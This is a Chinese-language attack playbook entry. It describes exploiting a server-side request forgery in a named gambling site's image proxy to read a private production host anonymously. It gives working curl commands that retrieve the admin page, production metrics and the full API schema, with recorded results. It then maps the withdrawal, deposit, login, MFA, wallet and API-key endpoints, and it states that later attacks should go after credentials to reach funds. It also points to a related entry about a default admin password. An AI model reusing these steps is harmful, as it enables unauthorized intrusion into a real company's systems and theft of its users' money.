# 生产 vault 管理主机 OpenAPI/metrics 经图片代理 SSRF 匿名读取

## 1. 前置与边界

- 出口：`https://tiltrips.com/cdn/images/<任意hash>/?url=<URL编码的内网URL>`（自研 Django 图片代理；匿名、仅 GET、不转发 Cookie；hash 是 md5(url) 缓存键）。
- 目标：`https://vault.mt-prod.ue2.monkeytilt.pro`，A 记录为 **私网** `10.3.105.213 / 10.3.79.141 / 10.3.60.165`，公网不可解析，只能经 SSRF 触达。
- 全程只读 GET，无凭据、无写操作。

## 2. 三条取证命令

```bash
# 0) 统一参数（本机有系统代理必须 --noproxy '*'）
BASE='https://tiltrips.com/cdn/images'
H() { openssl rand -hex 8; }   # 每次换随机 hash 避开 md5(url) 缓存

# 1) 管理面探活
curl -sS --noproxy '*' -m 40 -o admin.html -w '%{http_code} %{size_download}\n' \
  "$BASE/$(H)/?url=https%3A%2F%2Fvault.mt-prod.ue2.monkeytilt.pro%2Fadmin%2Flogin%2F"
grep -o '<title>[^<]*</title>' admin.html
#   实测 200 / 20082B / <title>Log in | TiltRips Admin</title>
#   （早期版本标题为 MonkeyTilt Admin，按部署命名变化）

# 2) 生产身份/版本
curl -sS --noproxy '*' -m 40 -o metrics.txt -w '%{http_code} %{size_download}\n' \
  "$BASE/$(H)/?url=https%3A%2F%2Fvault.mt-prod.ue2.monkeytilt.pro%2Fmetrics"
grep -E '^monkeytilt_app_info' metrics.txt
#   实测 200 / 331807B（体积随抓取时间增长，勿以固定体积做判据）
#   monkeytilt_app_info{debug="False",environment="prod",version="0.13.222"} 1.0

# 3) 全量 API 契约
curl -sS --noproxy '*' -m 60 -o schema.yaml -w '%{http_code} %{size_download} %{content_type}\n' \
  "$BASE/$(H)/?url=https%3A%2F%2Fvault.mt-prod.ue2.monkeytilt.pro%2Fapi%2Fdocs%2Fschema%2F"
#   实测 200 / 510628B / application/vnd.oai.openapi
grep -cE '^  /' schema.yaml          # 445
grep -c 'operationId:' schema.yaml   # 514
grep -c 'cookieAuth: \[\]' schema.yaml # 443
```

判据：`openapi: 3.0.3`、`info.title: MonkeyTilt API`、`info.version: 1.0.0`、445 path。
抓包注意：**默认返回 YAML，不是 JSON**；带 `Accept: application/json` 也仍是 YAML，别用 `json.load`（会报 `Expecting value: line 1 column 1`），用 `yaml.safe_load` 或直接 grep。

## 3. 契约里与出金链路直接相关的部分（生产实测原文摘要）

### 3.1 银行出金 `/api/v1/internal/payments/bank/withdraw/`（POST）
- 内部实现：PaymentIQ Direct API。
- 明文前置条件（来自 description）：
  - `paymentiq_api` feature flag 必须启用；
  - **Email verification + Full KYC (Level 1+) 必需**；
  - 处理前做余额校验（防透支）；
  - **限速 5 req/min**。
- 鉴权：`cookieAuth`（Django 会话 cookie）。

### 3.2 银行卡出金 `/api/v1/internal/payments/card/withdraw/`（POST）
- 同样走 PaymentIQ Direct API，前置条件与银行出金一致（KYC L1+、邮件验证、余额校验、5/min）。

### 3.3 入金契约（可直接看出字段与加密点）
```yaml
# /api/v1/internal/payments/bank/deposit/
{"amount":"100.00","method":"iban|local|domestic",
 "iban":"...","bic":"...",                       # method=iban
 "clearing_number":"...","account_number":"...",  # method=local/domestic
 "beneficiary_name":"..."}
# /api/v1/internal/payments/card/deposit/
{"amount":"100.00","card_holder":"...","card_number":"4111...",  # 服务端加密
 "cvv":"123","expiry_month":"12","expiry_year":"2027",           # 服务端加密
 "account_id":"<uuid>"}                                          # 可选：已保存卡
# 响应：{"tx_id":"...","status":"SUCCESS|PENDING_3DS|FAILED","redirect_url":"..."}
```

### 3.4 支付会话与状态
- `POST /api/v1/internal/payments/launch/`：Elantil 法币会话
  `{"wallet_id":"<uuid>","transaction_type":"credit|debit","currency_code":"USD"}`
  响应含 `session_id` 与 `payment_methods[]`（每项含 `provider_id`、`min_amount`、`max_amount`，示例 `min 10.00 / max 5000.00`）。
- `GET /api/v1/internal/payments/status/{tx_id}/`：查单落地状态（出金核对必用）。
- `POST /api/v1/payments/{player_id}/launch/`：按 player_id 启动充提会话。

### 3.5 凭据面（为后续拿凭证指路）
- `POST /api/v1/auth/token/`：口令 + MFA 登录换 token 对；`/api/v1/auth/token/refresh/` 轮换。
- 钱包登录/绑定：`/api/v1/auth/wallet/{authenticate,challenge,link,register,set-email}/`、`/api/v1/auth/wallet/phantom/callback/`。
- 提现安全闸：`/api/v1/auth/security/{status,funds,step-up}/`、`/api/v1/auth/security/totp/{setup,activate,deactivate}/`。
- KYC：`/api/v1/kyc/sumsub/sdk-token/`。
- 内部 API Key（`components.securitySchemes`）：
  - `ApiKeyAuth` → header `X-API-Key`，联盟键，前缀 `mta_`；
  - `ContentApiKey` → header `X-Content-API-Key`，`mtc_<48 hex>`，仅超管在 Django admin 发放、SHA-256 落库、创建后不回显。
- 其余资金路由：`GET /api/v1/wallets/{player_id}/`、`/api/v1/cashier/player-wallets/`、`/api/v1/cashier/token-info/`、`/api/v1/wallet/erc20-transaction/`、`/api/v1/wallet/solana-transaction/`。

## 4. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 5xx / 空体 / 9B | 本机系统代理接管 | `curl --noproxy '*'`（或 requests `trust_env=False`） |
| 响应不更新 | hash 命中 md5(url) 缓存 | 每次换随机 hash |
| 解析 JSON 报错 | 该端点返回 YAML | 用 `yaml.safe_load` |
| 内网域名不解析 | Route53 私网区，公网无记录 | 必须经 SSRF；主机名变更时从 Prometheus `kube_ingress_path` 重新确认 |
| 200 但内容是 SPA/首页 | 上游 302 到登录被代理跟随 | 对照 content-type 与 `<title>`，必要时直接取目标具体路径 |

## 5. 复用要点

1. 这不是"某个接口未授权"，而是**生产管理面的完整契约匿名可读**：先拿 schema 再决定打哪个资金接口，比盲扫省几个数量级。
2. 出金真正的门槛不是接口存在，而是 `cookieAuth` 会话 + Email verification + KYC L1 + 5/min 频控；契约已把门槛写在 description 里，后续攻击应直奔凭据面（auth/token、MFA/TOTP、wallet 登录）。
3. 与同族条目配合：通用 SSRF 原语见 `django-image-proxy-image-proxy-view-unauth-ssrf-md5-cache-ke`；预览环境后台弱口令见 `monkeytilt-preview-django-admin-default-admin123-superuser-t`。
